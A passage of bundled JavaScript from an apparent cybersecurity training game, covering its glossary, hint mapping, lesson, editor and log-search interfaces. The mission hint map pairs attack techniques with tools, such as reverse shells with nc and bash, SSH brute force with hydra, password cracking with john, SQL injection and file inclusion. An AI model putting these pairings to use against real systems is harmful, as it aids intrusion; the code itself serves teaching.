      }
      const name = w[i].v, spec = SPEC[name] || {};
      let end = i + 1;
      while (end < w.length && !w[end].op) end++;
      if (WORDS[name]) {
        push(name, WORDS[name]);
        i++;
        continue;
      }
      if (name === "sudo" && w[i + 1] && !w[i + 1].op && w[i + 1].v[0] !== "-") {
        push("sudo", "run what follows as root, the user who may do everything");
        i++;
        continue;
      }
      if (name[0] === "/" || name[0] === ".") push(w[i].raw, "start the program at this place");
      else push(w[i].raw, about(name));
      const args = w.slice(i + 1, end), opts2 = name[0] === "/" ? SPEC.bash.o : spec.o || {}, all = args.map((x) => x.v);
      let pos = 0;
      for (let k = 0; k < args.length; k++) {
        const { raw, v } = args[k], o = Object.hasOwn(opts2, v) ? opts2[v] : void 0;
        if (Array.isArray(o)) {
          const n = args[++k];
          push(n ? `${raw} ${n.raw}` : raw, say(o[0], n?.v || ""));
        } else if (o) push(raw, say(o, v, all));
        else if (/^-\d+$/.test(v) && (name === "head" || name === "tail")) push(raw, `only the ${name === "head" ? "first" : "last"} ${v.slice(1)} lines`);
        else if (spec.rest) {
          push(args.slice(k).map((x) => x.raw).join(" "), spec.rest(all.slice(k).join(" ")));
          break;
        } else if (/^-[a-zA-Z]{2,}$/.test(v) && [...v.slice(1)].every((c3) => typeof opts2["-" + c3] === "string")) push(raw, [...v.slice(1)].map((c3) => `${c3}: ${opts2["-" + c3]}`).join("; "));
        else push(raw, v[0] === "-" && v.length > 1 && !v.startsWith("--wordlist") && v !== "--show" ? "" : say(spec.a, v, pos++, all) || "");
      }
      i = end;
    }
    return out;
  }
  var LEAD = /^(?:(?:Terminal \d|From the terminal|On the soc console|Check it|To check|Then|Try|So|Yours is KEY-soc\. Then|or edit with|Save the hash to a file)\s*:|then:?|and then|and|or|Use sed, e\.g\.|Check it with)\s+/i;
  var PROSE = /^\S+ (?:the|is|to|it|puts|shows|lists|can|with|back|twice|once|again|\/\w+ with)\b/;
  function hintCommands(hint, isCommand2) {
    const out = [], quotes = [];
    const safe = hint.replace(/"[^"]*"|'[^']*'/g, (q) => `${quotes.push(q) - 1}`);
    for (let s2 of safe.split(/\s{3,}|,?\s+then:?\s+|\s+—\s+|\s{2}(?=[a-z(])|(?<=\S)\s*;\s+(?=sudo)|\.\s+(?=[A-Z]|sudo )|:\s+(?=[a-z])/)) {
      s2 = s2.trim();
      for (let p; p !== s2; ) {
        p = s2;
        s2 = s2.replace(LEAD, "").trim();
      }
      s2 = s2.replace(/,\s+with the\s.*$/, "").replace(/\s+(?:once you are|shows?|and look|and read)\s.*$/, "").replace(/\u0001(\d+)\u0002/g, (_, n) => quotes[n]).replace(/,$/, "");
      const bare = s2.replace(/^sudo\s+(?!-)/, "");
      if ((isCommand2(bare.split(/\s/)[0]) || bare.startsWith("/tmp/")) && !PROSE.test(bare) && !/[a-z]\.$/.test(bare) && !out.includes(s2)) out.push(s2);
    }
    return out;
  }

  // src/glossary/match.js
  var ENTRIES = [...COMMAND_ENTRIES, ...TERMS].sort((a, b) => a.title.replace(/^\W+/, "").localeCompare(b.title.replace(/^\W+/, ""), "en", { sensitivity: "base" }));
  var byId = new Map(ENTRIES.map((e) => [e.id, e]));
  for (const e of ENTRIES) Object.assign(e, { how: "", use: [], watch: "" }, lessons_default[e.id]);
  var inShort = (name) => byId.get("cmd:" + name)?.text.replace(/^[A-Z]\w+(?: \w+){0,2}\. /, "").split(/(?<=[.?])\s/)[0].replace(/\.$/, "") || "";
  var breakdown = (line) => explain(line, inShort);
  var exact = /* @__PURE__ */ new Map();
  var loose = /* @__PURE__ */ new Map();
  for (const e of ENTRIES) for (const n of e.names) (e.command || /[A-Z]/.test(n) ? exact : loose).set(n, e);
  var lookup = (s2) => exact.get(s2) || loose.get(s2.toLowerCase());
  var quote = (s2) => s2.replace(/[.*+?^${}()|[\]\\/]/g, "\\$&");
  var names = [...new Set(ENTRIES.flatMap((e) => e.names))].sort((a, b) => b.length - a.length);
  var FIND = new RegExp(`(?<![\\w./:@=$-])(?:${names.map(quote).join("|")})(?![\\w=@]|[:/.-]\\w|:\\/)`, "gi");
  var AT_START = /(?:^|[|;&(]|\bsudo|\b[Tt]ry:|\bthen:|-exec)\s*$/;
  var HAS_ARGS = /^\s+(?:-{1,2}\w|[/~'"|]|\.\.?(?:\s|$)|[\w./-]+\.(?:txt|log|md|conf|csv|sh|py|bak|bin|enc)\b)/;
  var usedAsCommand = (text, i, end, code3) => code3 ? AT_START.test(text.slice(0, i)) : HAS_ARGS.test(text.slice(end));
  function findTerms(text, { code: code3 = false, seen = /* @__PURE__ */ new Set() } = {}) {
    const out = [];
    FIND.lastIndex = 0;
    for (let m2; m2 = FIND.exec(text); ) {
      const start = m2.index, end = start + m2[0].length;
      let e = lookup(m2[0]);
      if (e?.command && COMMON_WORDS.has(m2[0]) && !usedAsCommand(text, start, end, code3)) e = loose.get(m2[0].toLowerCase());
      if (!e || seen.has(e.id)) continue;
      seen.add(e.id);
      out.push({ start, end, entry: e });
    }
    return out;
  }
  var define = (s2) => {
    const q = s2.trim();
    return lookup(q) || lookup(q.toLowerCase()) || lookup(q.toUpperCase()) || null;
  };
  function search(q, cat = "") {
    const s2 = q.trim().toLowerCase();
    const pool = cat ? ENTRIES.filter((e) => e.cat === cat) : ENTRIES;
    if (!s2) return pool;
    const score = (e) => {
      const n = [e.title, ...e.names].map((x) => x.toLowerCase());
      if (n.includes(s2)) return 0;
      if (n.some((x) => x.startsWith(s2))) return 1;
      if (n.some((x) => x.includes(s2))) return 2;
      return s2.length > 2 && `${e.text} ${e.why || ""} ${e.how}`.toLowerCase().includes(s2) ? 3 : 9;
    };
    return pool.map((e) => [score(e), e]).filter(([n]) => n < 9).sort((a, b) => a[0] - b[0]).map(([, e]) => e);
  }

  // src/glossary/hints.js
  var MAP = {
    "term-1": "$pwd $ls path, $cat, $cd path $cat, hidden-file $ls home-folder, flag $submit",
    "term-2": "$wc log, $grep http-status, $awk $sort $uniq pipe, $cat flag",
    "term-perms": "permissions $ls, $chmod permissions, ssh-key $ssh permissions, $chmod ssh-key, ssh-key $ssh, permissions $chmod $cat",
    "net-address": "ip-address $ip network-interface, gateway $ip routing-table, $ping icmp gateway, arp mac-address $ip, subnet cidr gateway $ip, $curl http",
    "net-ports": "port loopback $ss, open-port $nc, open-port $nmap firewall, port-scan $nmap, banner $nc",
    "pkt-handshake": "handshake $tcpdump $nc, tcp-flags open-port $tcpdump, open-port firewall $tcpdump, open-port tcp-flags $tcpdump, http-header $tcpdump $curl",
    "recon-1": "ping-sweep $nmap cidr, port-scan $nmap banner, bind open-port $nmap, html $curl",
    "def-harden": "sshd-config $ssh $sudo, root $sed sshd-config, ssh-key $sed brute-force, $systemctl service, default-deny $ufw firewall, hardening $cat",
    "term-services": "process pid $top, $kill pid, service $systemctl, $systemctl service, port $ss loopback, $curl loopback",
    "term-crypto": "encoding $base64, hash integrity $sha256sum, encryption $openssl symmetric, decryption $openssl",
    "recon-dns": "dns-record $dig, zone-transfer $dig, dns-record reconnaissance, $gobuster wordlist, $curl backup",
    "def-brute": "brute-force log $grep $uniq, fail2ban $sed, $systemctl fail2ban, $fail2ban-client fail2ban, ssh-key sshd-config $sed, $labcheck hardening",
    "net-subnet": "cidr subnet $ipcalc, subnet $ipcalc, broadcast subnet, cidr subnet, subnet cidr $ip $ipcalc, $ip cidr, $curl",
    "net-dns": "dns-record $dig, dns-record $dig, reverse-dns $dig, $curl dns, $getent hosts-file $dig, hosts-file $sed, $curl hosts-file",
    "pkt-cleartext": "pcap $tcpdump packet, http $tcpdump ip-address, plaintext sniffing $tcpdump, https tls $tshark, session cookie $curl",
    "nd-firewall": "attack-surface $nmap, firewall $ufw, rule-order $ufw, rule-order $ufw least-privilege, least-privilege $ufw, $labcheck firewall",
    "web-sqli": "sql-injection $curl sql, sql-injection http-status $curl, union-select hash $curl, cracking $john md5, cookie session $curl",
    "creds-1": "port-scan $nmap ssh-protocol, brute-force $hydra wordlist, $ssh credentials, foothold $cat",
    "def-hunt": "siem brute-force detection-rule, breach siem, privilege-escalation persistence backdoor, firewall $ufw, $sudo $cat",
    "web-lfi": "parameter $curl, lfi etc-passwd $curl, etc-passwd account, lfi config-file $curl, credential-stuffing $ssh, $cat flag",
    "def-ransom": "ransomware siem, containment $isolate, ransomware $ls, backup integrity $sha256sum, $cp $rm backup, $labcheck",
    "net-route": "hop $traceroute router, routing-table $traceroute, routing-table $ip, routing-table $ip, $traceroute hop, $curl",
    "net-trouble": "network-interface osi $ip, gateway $ip $ping, routing-table $ip $ping, gateway routing-table $ip, dns resolv-conf $tee, $curl osi",
    "pkt-scan": "port-scan tcp-flags $tcpdump, port-scan $tcpdump $wc, open-port tcp-flags $tcpdump, http $tshark, exfiltration $tcpdump",
    "nd-segment": "segmentation $nc, default-deny $ufw router, segmentation $ufw, least-privilege $ufw, default-deny $ufw, segmentation $nc, $labcheck segmentation",
    "privesc-1": "sudoers $sudo, privilege-escalation $find, root $cat",
    "def-webfix": "sql-injection union-select $curl, config-file $ssh, prepared-statement escaping idor command-injection $sed, $systemctl config-file, sql-injection prepared-statement, $cat",
    "web-cmdi": "parameter $curl, command-injection $id, reverse-shell $nc, reverse-shell command-injection $bash, service-account $cat",
    "privesc-cron": "cron $cat, permissions cron $ls, suid $chmod redirect-output, suid $ls, suid $bash, root $cat",
    "def-persist": "backdoor $ss socket, $kill persistence, persistence cron $pkill, uid $awk $userdel, ssh-key persistence $sed, $labcheck persistence",
    "pkt-beacon": "pcap $tshark, beacon $tcpdump, beacon $tcpdump, beacon containment, dns-tunnel $tshark, dns-tunnel hexadecimal $xxd",
    "nd-arp": "mitm $traceroute hop, arp-spoofing mac-address $ip, arp-spoofing $tcpdump, mac-address arp, arp $ip, $traceroute mitm, $labcheck arp-spoofing"
  };
  var HINTS = Object.fromEntries(Object.entries(MAP).map(([id, s2]) => [id, s2.split(",").map((g) => g.trim().split(" ").map((x) => x.replace("$", "cmd:")))]));
  var isCommand = /* @__PURE__ */ ((names2) => (n) => names2.has(n))(new Set(COMMAND_ENTRIES.map((e) => e.title)));
  var SUPPORT = /* @__PURE__ */ new Set(["cmd:cat", "cmd:exit", "cmd:submit", "cmd:head", "cmd:cd", "flag"]);
  var IDEAS = [[/UNION SELECT/i, "union-select"], [/category=bags'/, "sql-injection"], [/john /, "cracking"], [/hydra /, "brute-force"], [/robots\.txt/, "robots"], [/-b "session=/, "cookie"], [/authorized_keys|ssh -i|publickey/, "ssh-key"], [/cron\.d/, "cron"], [/sudoers/, "sudoers"], [/find .* -exec/, "privilege-escalation"], [/nmap -sn/, "ping-sweep"], [/filtered/, "open-port"], [/\btype:|\bip:\d|Watch the alerts/, "siem"], [/user number 0/, "uid"], [/isolate /, "containment"], [/auth\.log/, "log"], [/ls -la/, "hidden-file"], [/> ?~?\//, "redirect-output"], [/usermod -L/, "account"]];
  function forHint(text, { missionId, step } = {}) {
    const commands = hintCommands(text || "", isCommand);
    let ids = HINTS[missionId]?.[step];
    if (!ids) {
      const found = new Set(commands.flatMap((c3) => findTerms(c3, { code: true }).map((x) => x.entry.id)).filter((id) => id.startsWith("cmd:")));
      for (const [re, id] of IDEAS) if (re.test(text)) found.add(id);
      if (found.size < 2) findTerms(text || "").forEach((x) => found.add(x.entry.id));
      ids = [...found];
      const main2 = ids.filter((id) => !SUPPORT.has(id));
      ids = (main2.length ? main2 : ids).slice(0, 4);
    }
    return { entries: ids.map((id) => byId.get(id)).filter(Boolean), commands };
  }

  // src/ui/glossary.js
  function linkTerms(root) {
    const seen = new Set([...root.querySelectorAll("[data-gl]")].map((x) => x.dataset.gl));
    const walk = document.createTreeWalker(root, NodeFilter.SHOW_TEXT, { acceptNode: (n) => n.parentElement.closest("button,a,input,textarea,[data-gl]") ? NodeFilter.FILTER_REJECT : NodeFilter.FILTER_ACCEPT });
    const nodes = [];
    while (walk.nextNode()) nodes.push(walk.currentNode);
    for (const n of nodes) {
      const text = n.data, hits = findTerms(text, { code: !!n.parentElement.closest("code,strong"), seen });
      if (!hits.length) continue;
      const parts = [];
      let at = 0;
      for (const { start, end, entry } of hits) {
        parts.push(text.slice(at, start), h("span", { class: "gl", "data-gl": entry.id, role: "button", tabindex: "0", "aria-haspopup": "dialog" }, text.slice(start, end)));
        at = end;
      }
      n.replaceWith(...parts, text.slice(at));
    }
    return root;
  }
  var hintOf = /* @__PURE__ */ new WeakMap();
  function addHintLinks(hint, text, where) {
    const ctx = forHint(text, where);
    if (!ctx.entries.length) return hint;
    hintOf.set(hint, ctx);
    hint.append(h("div", { class: "hint-gl" }, h("span", {}, "Learn how it works:"), ...ctx.entries.map((e) => h("button", { class: e.command ? "mono" : "", "data-go": e.id, onclick: () => openEntry(e.id, ctx) }, e.title))));
    return hint;
  }
  function openEntry(id, ctx, rect, back) {
    if (onOpen(id, ctx) === false) showCard(id, rect || document.querySelector(`[data-go="${id}"]`)?.getBoundingClientRect() || new DOMRect(40, 60), back);
  }
  var sec = (title, ...kids) => h("section", { class: "gl-sec" }, h("h5", {}, title), ...kids);
  var pieces = (line) => h("div", { class: "gl-line" }, h("code", {}, line), h("dl", { class: "gl-pieces" }, ...breakdown(line).flatMap((r) => [h("dt", {}, r.part), h("dd", {}, r.means)])));
  var related = (e, go) => {
    const see = e.see.map((id) => byId.get(id)).filter(Boolean);
    return see.length ? h("div", { class: "gl-see" }, h("h5", {}, "Related"), ...see.map((x) => h("button", { onclick: () => go(x.id) }, x.title))) : null;
  };
  function brief(e, go) {
    const ex = e.use[0]?.[0] || e.examples?.[0];
    return [h("p", { class: "gl-text" }, e.text), e.why && h("p", { class: "gl-why" }, h("b", {}, "Why it matters "), e.why), ex && sec("Example", h("code", {}, ex)), related(e, go)].filter(Boolean);
  }
  function lesson(e, go, ctx) {
    const uses = (line) => new RegExp(`(^|[\\s|;(/"])${e.title.replace(/\W/g, "\\$&")}(\\s|"|$)`).test(line);
    const lines2 = !ctx ? [] : e.command ? ctx.commands.filter(uses) : ctx.first === e.id ? ctx.commands : [];
    const examples = e.examples || [], rich = e.command && !lines2.length ? [...examples].sort((a, b) => breakdown(b).length - breakdown(a).length)[0] : null;
    return [
      h("p", { class: "gl-text" }, e.text),
      lines2.length && sec(lines2.length > 1 ? "The commands in your hint, piece by piece" : "The command in your hint, piece by piece", ...lines2.map(pieces)),
      e.how && sec("How it works", h("p", {}, e.how)),
      e.why && sec("Why it matters", h("p", {}, e.why)),
      e.usage && sec("How to type it", h("code", {}, e.usage)),
      e.use.length ? sec("Try it", h("dl", { class: "gl-try" }, ...e.use.flatMap(([c3, d]) => [h("dt", {}, h("code", {}, c3)), h("dd", {}, d)]))) : examples.length > 1 ? sec("Examples", ...examples.map((x) => h("code", {}, x))) : null,
      rich && breakdown(rich).length > 1 && sec("Piece by piece", pieces(rich)),
      e.watch && sec("Watch out", h("p", {}, e.watch)),
      e.options?.length ? sec("Options", h("pre", {}, e.options.join("\n"))) : null,
      related(e, go)
    ].filter(Boolean);
  }
  var heading = (e) => h("div", { class: "gl-h" }, h("h4", { class: e.command ? "mono" : "" }, e.title), h("span", { class: "gl-cat" }, e.command ? "Command" : e.cat));
  var card = null;
  var onOpen = () => {
  };
  function closeCard() {
    if (!card) return;
    const { node, back } = card;
    card = null;
    node.remove();
    if (back?.isConnected) back.focus({ preventScroll: true });
  }
  function showCard(id, rect, back) {
    if (card) card.node.remove();
    const node = h("div", { class: "gl-card", role: "dialog", "aria-label": "Explanation" });
    const fill2 = (e) => {
      node.replaceChildren(
        h("div", { class: "gl-top" }, heading(e), h("button", { class: "gl-x", "aria-label": "Close", html: ICON.x, onclick: closeCard })),
        h("div", { class: "gl-body" }, ...brief(e, (to) => fill2(byId.get(to)))),
        h("div", { class: "gl-foot" }, h("button", { onclick: () => {
          if (onOpen(e.id) === false) return;
          card = null;
          node.remove();
        } }, "Full explanation"), h("kbd", {}, "Esc"))
      );
      place();
    };
    const place = () => {
      const w = node.offsetWidth, ht = node.offsetHeight, gap = 8, W2 = innerWidth, H2 = innerHeight;
      const below = rect.bottom + gap + ht <= H2 - gap, above = rect.top - gap - ht >= gap;
      node.style.left = Math.max(gap, Math.min(rect.left, W2 - w - gap)) + "px";
      node.style.top = (below ? rect.bottom + gap : above ? rect.top - gap - ht : Math.max(gap, H2 - ht - gap)) + "px";
    };
    document.body.append(node);
    card = { node, back };
    fill2(byId.get(id));
  }
  function wordAt(line, x, y) {
    const walk = document.createTreeWalker(line, NodeFilter.SHOW_TEXT), r = document.createRange();
    while (walk.nextNode()) {
      const n = walk.currentNode;
      r.selectNodeContents(n);
      if (![...r.getClientRects()].some((b) => x >= b.left && x <= b.right && y >= b.top && y <= b.bottom)) continue;
      for (const m2 of n.data.matchAll(/[\w/][\w./-]*/g)) {
        r.setStart(n, m2.index);
        r.setEnd(n, m2.index + m2[0].length);
        const b = [...r.getClientRects()].find((q) => x >= q.left && x <= q.right && y >= q.top && y <= q.bottom);
        if (b) return { word: m2[0].replace(/[.:-]+$/, ""), rect: b };
      }
    }
    return null;
  }
  function initGlossary({ open }) {
    onOpen = open;
    let back = null;
    document.addEventListener("mousedown", (e) => {
      if (card && !card.node.contains(e.target)) {
        card.back = null;
        closeCard();
      }
      const g = e.target.closest?.(".gl");
      if (!g) return;
      back = document.activeElement;
      if (!g.closest("code")) {
        e.preventDefault();
        e.stopPropagation();
      }
    }, true);
    document.addEventListener("click", (e) => {
      const g = e.target.closest?.(".gl");
      if (g) {
        if (getSelection().toString()) return;
        const ctx = hintOf.get(g.closest(".hint"));
        if (ctx) {
          openEntry(g.dataset.gl, ctx, g.getClientRects()[0], back);
          return;
        }
        showCard(g.dataset.gl, g.getClientRects()[0], back);
        if (back !== document.body) back?.focus?.({ preventScroll: true });
        return;
      }
      const line = e.ctrlKey && e.target.closest?.(".term-line");
      if (!line) return;
      const hit = wordAt(line, e.clientX, e.clientY), entry = hit && define(hit.word);
      if (entry) showCard(entry.id, hit.rect, document.activeElement);
    });
    document.addEventListener("keydown", (e) => {
      if (e.key === "F1") {
        e.preventDefault();
        closeCard();
        open();
        return;
      }
      if (card && e.key === "Escape") {
        e.preventDefault();
        e.stopPropagation();
        closeCard();
        return;
      }
      const g = (e.key === "Enter" || e.key === " ") && e.target.closest?.(".gl");
      if (g && hintOf.has(g.closest(".hint"))) {
        e.preventDefault();
        openEntry(g.dataset.gl, hintOf.get(g.closest(".hint")), g.getClientRects()[0], g);
        return;
      }
      if (g) {
        e.preventDefault();
        showCard(g.dataset.gl, g.getClientRects()[0], g);
        card.node.querySelector(".gl-x").focus();
      }
    }, true);
    document.addEventListener("scroll", (e) => {
      if (card && !card.node.contains(e.target) && !e.target.closest?.(".term")) closeCard();
    }, true);
    addEventListener("resize", closeCard);
  }
  function GlossaryApp(startId, startCtx) {
    let cat = "", cur = null, hint = null;
    const trail = [];
    const input = h("input", { placeholder: `Search ${ENTRIES.length} terms and commands`, spellcheck: "false", "aria-label": "Search the glossary" });
    const chips = h("div", { class: "gl-chips" }), list2 = h("div", { class: "gl-list" }), detail = h("div", { class: "gl-detail" });
    const node = h("div", { class: "glossary" }, h("div", { class: "gl-side" }, h("div", { class: "gl-q" }, input), chips, list2), detail);
    const mark2 = () => list2.querySelectorAll("button").forEach((b) => b.classList.toggle("sel", b.dataset.id === cur));
    const show2 = (id, { keep: keep2 = true, ctx } = {}) => {
      const e = byId.get(id);
      if (!e) return;
      if (ctx) hint = { ...ctx, first: id };
      if (keep2 && cur && cur !== id) trail.push(cur);
      cur = id;
      node.classList.add("reading");
      mark2();
      const backBtn = h("button", { class: "gl-back", onclick: () => {
        const p = trail.pop();
        if (p) show2(p, { keep: false });
        else {
          node.classList.remove("reading");
          input.focus();
        }
      } }, h("span", { class: "ic", html: ICON.back }), trail.length ? byId.get(trail.at(-1)).title : "All terms");
      if (!trail.length) backBtn.classList.add("root");
      detail.replaceChildren(backBtn, heading(e), ...lesson(e, show2, hint));
      detail.scrollTop = 0;
      requestAnimationFrame(reveal);
    };
    const reveal = () => {
      const sel = list2.querySelector(".sel");
      if (sel) {
        const top = sel.offsetTop - list2.offsetTop;
        if (top < list2.scrollTop || top + sel.offsetHeight > list2.scrollTop + list2.clientHeight) list2.scrollTop = top - list2.clientHeight / 3;
      }
    };
    const render = () => {
      const hits = search(input.value, cat);
      list2.replaceChildren(...hits.map((e) => h("button", { "data-id": e.id, onclick: () => {
        trail.length = 0;
        hint = null;
        show2(e.id, { keep: false });
      } }, h("span", { class: e.command ? "nm mono" : "nm" }, e.title), h("span", { class: "gl-cat" }, e.command ? "Command" : e.cat))));
      if (!hits.length) list2.append(h("div", { class: "gl-none" }, `Nothing matches "${input.value.trim()}"${cat ? ` in ${cat}` : ""}.`, cat && search(input.value).length ? h("button", { class: "gl-all", onclick: () => {
        cat = "";
        drawChips();
        render();
        input.focus();
      } }, "Search all categories") : null));
      list2.scrollTop = 0;
      mark2();
    };
    const chip = (label, v) => h("button", { class: v === cat ? "on" : "", "aria-pressed": String(v === cat), onclick: () => {
      cat = v;
      drawChips();
      render();
    } }, label);
    const drawChips = () => chips.replaceChildren(chip("All", ""), ...CATEGORIES.map((c3) => chip(c3, c3)));
    input.addEventListener("input", () => {
      node.classList.remove("reading");
      render();
    });
    input.addEventListener("keydown", (e) => {
      if (e.key === "Enter") list2.querySelector("button")?.click();
      else if (e.key === "ArrowDown") {
        e.preventDefault();
        list2.querySelector("button")?.focus();
      }
    });
    list2.addEventListener("keydown", (e) => {
      const d = { ArrowDown: "nextElementSibling", ArrowUp: "previousElementSibling" }[e.key];
      if (!d) return;
      e.preventDefault();
      (document.activeElement[d] || (d[0] === "p" ? input : null))?.focus();
    });
    drawChips();
    render();
    detail.append(h("div", { class: "gl-none" }, "Pick a word to see what it means."));
    if (startId) show2(startId, { keep: false, ctx: startCtx });
    return { icon: ICON.glossary, title: "Glossary", sub: `${ENTRIES.length} entries`, node, glossary: true, show: show2, focus: () => {
      if (!node.contains(document.activeElement)) input.focus();
    } };
  }

  // src/ui/apps.js
  function TermApp(session2, entry, wm2) {
    const t2 = new Terminal(session2, entry, { onEdit: (ctx) => wm2.open(EditorApp(session2, ctx, wm2)) });
    session2.terms.push(t2);
    return { icon: ICON.term, title: "Terminal", sub: `${entry.user}@${entry.host}`, node: t2.root, focus: () => t2.focus(), term: t2, dispose: () => {
      const i = session2.terms.indexOf(t2);
      if (i >= 0) session2.terms.splice(i, 1);
    } };
  }
  function EditorApp(session2, ctx, wm2) {
    const { host, path, user, fs } = ctx;
    const canWrite = fs.canCreate(user, path);
    const ta = h("textarea", { spellcheck: "false" }, fs.read(path) || "");
    if (!canWrite) ta.readOnly = true;
    const node = h(
      "div",
      { class: "editor" },
      h("div", { class: "eh" }, ICON_span(ICON.edit), h("span", {}, path), h("span", { class: "muted" }, canWrite ? `${host.name} \u2014 editing` : `${host.name} \u2014 read only`)),
      ta,
      h(
        "div",
        { class: "ef" },
        h("button", { class: "cancel", onclick: () => win.close() }, "Close"),
        canWrite && h("button", { class: "save", onclick: () => {
          fs.put(path, ta.value, fs.get(path) ? {} : { owner: user.name });
          session2.w.emit("fs", { host: host.name, path });
          wm2.toast("Saved " + path, "good");
          win.close();
        } }, "Save (write)")
      )
    );
    const app = { icon: ICON.edit, title: "Editor", sub: path.split("/").pop(), node, focus: () => ta.focus() };
    const win = { close: () => wm2.closeApp(app) };
    app._win = win;
    app.bindWin = (w) => win.close = () => wm2.close(w);
    return app;
  }
  var ICON_span = (i) => h("span", { class: "ic", html: i });
  function askRow(session2) {
    const input = h("input", { spellcheck: "false", autocomplete: "off", placeholder: "your answer", "aria-label": "Your answer" });
    const say2 = h("span", { class: "say", role: "status" });
    const go = () => {
      const v = input.value.trim();
      if (!v) return;
      const e = session2.w.emit("answer", { v, reply: null });
      if (!e.reply) return;
      say2.textContent = e.reply.msg;
      say2.className = "say " + (e.reply.ok ? "ok" : "no");
    };
    input.addEventListener("keydown", (e) => {
      if (e.key === "Enter") go();
    });
    return h("div", { class: "ask" }, input, h("button", { onclick: go }, "Answer"), say2);
  }
  function LessonApp(session2, wm2) {
    const m2 = session2.mission;
    const say2 = h("div", { class: "radio-last", hidden: true });
    const head = h("div", {}), stepsEl = h("ul", { class: "steps" });
    const progFill = h("i");
    const badge = h("div", { class: "win-badge" }, ICON_span(ICON.check), m2.track === "Campaign" ? "Chapter complete" : "Mission complete!");
    let rows2 = [], doneCount = -1;
    const draw = () => {
      const level = session2.level;
      stepsEl.className = "steps lv-" + level;
      stepsEl.innerHTML = "";
      head.innerHTML = "";
      if (level === "expert") {
        head.append(h("div", { class: "goal" }, h("b", {}, "Your goal"), h("div", { html: md(goalOf(m2)) })), h("div", { class: "locked tiny" }));
      } else head.append(h("div", { html: md(m2.brief) }));
      rows2 = m2.steps.map((st, i) => {
        const box = h("div", { class: "box" }, String(i + 1)), txt = h("div", { class: "txt" }, h("div", { class: "do", html: md(st.do) }), level !== "expert" && st.ask && askRow(session2));
        if (level !== "expert" && st.hint) {
          const hint = h("div", { class: "hint", html: md(st.hint) }), open = level === "beginner";
          if (open) {
            hint.classList.add("show");
            for (const k of commandsIn(st.hint, MAN)) hint.append(h("div", { class: "cmd-note" }, h("code", {}, k), " " + MAN[k].d));
          } else txt.append(h("button", { class: "hintbtn", onclick: () => hint.classList.toggle("show") }, "Show hint"));
          addHintLinks(hint, st.hint, { missionId: m2.id, step: i });
          txt.append(hint);
        }
        const row = h("li", { class: "step", "data-i": i }, box, txt);
        stepsEl.append(row);
        return { row, box };
      });
      if (level !== "expert") [head.firstChild, ...stepsEl.querySelectorAll(".do, .hint")].forEach((b) => linkTerms(b));
      stepsEl.append(h("li", { class: "later tiny muted" }));
    };
    const picker = DifficultyPicker({ compact: true, get: () => session2.level, set: (id) => {
      session2.setLevel(id);
      draw();
      refresh();
    } });
    const node = h(
      "div",
      { class: "lesson" },
      h("div", { class: "lesson-h" }, h("div", { class: "track" }, m2.track === "Campaign" ? `Chapter ${m2.number} \xB7 ${m2.place}` : `${m2.track} \xB7 Level ${m2.level}`), h("h2", {}, m2.title), picker),
      h("div", { class: "lesson-body" }, say2, head, stepsEl),
      h("div", { class: "lesson-foot" }, h("div", { class: "bar-prog" }, progFill), badge)
    );
    const refresh = () => {
      const ok2 = rows2.map((_, i) => session2.stepDone(i)), done = ok2.filter(Boolean).length, firstOpen = ok2.indexOf(false), expert = session2.level === "expert";
      rows2.forEach((s2, i) => {
        s2.row.classList.toggle("done", ok2[i]);
        if (ok2[i]) s2.box.innerHTML = ICON.check;
        else s2.box.textContent = String(i + 1);
        s2.row.classList.toggle("active", !expert && i === firstOpen);
        s2.row.hidden = !ok2[i] && (expert || session2.level === "beginner" && i !== firstOpen);
      });
      const later = session2.level === "beginner" ? rows2.filter((s2) => s2.row.hidden).length : 0;
      stepsEl.lastChild.hidden = !later;
      stepsEl.lastChild.textContent = later === 1 ? "One more step after this." : `${later} more steps after this.`;
      const state = progressOf(m2, session2.level, (i) => ok2[i]);
      if (expert) {
        const need = (/* @__PURE__ */ new Set([...mustOf(m2), m2.steps.length - 1])).size;
        head.querySelector(".locked").textContent = state.won ? "" : state.flagOnly ? "You have the flag, but the job is not finished. Read the goal again." : `What you achieve shows up here. ${need - state.left.length} of ${need} done.`;
      }
      progFill.style.width = `${(expert ? state.won ? 1 : done / (rows2.length + 1) : done / rows2.length) * 100}%`;
      if (done > doneCount) {
        if (doneCount >= 0 && !state.won && m2.track !== "Campaign") wm2.toast(expert ? "That counted \u2713" : `Step ${done} done \u2713`, "good");
        doneCount = done;
      }
      badge.classList.toggle("show", state.won);
      if (state.won && !session2._won) session2.win();
    };
    session2.onSay = (text) => {
      say2.hidden = false;
      say2.textContent = text;
    };
    draw();
    const off = session2.w.on(() => refresh());
    session2.onCheck = refresh;
    refresh();
    return { icon: m2.track === "Defense" ? ICON.shield : m2.track === "Attack" ? ICON.target : ICON.book, title: "Lesson", sub: m2.title, node, focus: refresh, dispose: () => off() };
  }
  function LogApp(session2, wm2) {
    const w = session2.w;
    const input = h("input", { placeholder: "e.g.  type:ssh_fail | count by ip > 5 in 60s", spellcheck: "false" });
    const result = h("div", { class: "result" });
    const summary = h("div", { class: "summary", style: { display: "none" } });
    const chips = ["type:ssh_fail | count by ip > 5 in 60s", 'source:auth "Failed password"', "type:ssh_ok", "type:privesc", "type:useradd", "source:web status:404", '"union select"'];
    let last = "";
    const render = (q) => {
      last = q;
      result.innerHTML = "";
      let r;
      try {
        r = runQuery(q || "", w.events);
      } catch (e) {
        summary.style.display = "block";
        summary.textContent = e.message;
        return;
      }
      const hits = r.hits.slice(-400);
      summary.style.display = "block";
      if (r.groups) {
        summary.innerHTML = `${r.hits.length} events match. ${r.alerts.length ? `<span class="an-yellow">\u26A0 ${r.alerts.length} group(s) cross the threshold.</span>` : "No group crosses the threshold."}`;
        r.groups.slice(0, 30).forEach(([k, n]) => {
          const hot = r.alerts.some((a) => a.key === k);
          result.append(h("div", { class: "grp" }, h("span", { class: hot ? "an-yellow" : "" }, k || "(all)"), h("b", {}, String(n))));
        });
        session2.onLogQuery?.(q, r);
      } else {
        summary.textContent = `${r.hits.length} matching events${q ? "" : " (showing recent)"}`;
        (q ? hits : w.events.slice(-250)).forEach((e) => result.append(logLine(e, r.hits.includes(e))));
        session2.onLogQuery?.(q, r);
      }
      result.scrollTop = result.scrollHeight;
    };
    const go = () => render(input.value.trim());
    input.addEventListener("keydown", (e) => {
      if (e.key === "Enter") go();
    });
    const node = h(
      "div",
      { class: "logv" },
      h("div", { class: "q" }, input, h("button", { onclick: go }, "Search")),
      h("div", { class: "chips" }, ...chips.map((c3) => h("button", { onclick: () => {
        input.value = c3;
        go();
      } }, c3))),
      summary,
      result
    );
    const off = w.on((e) => {
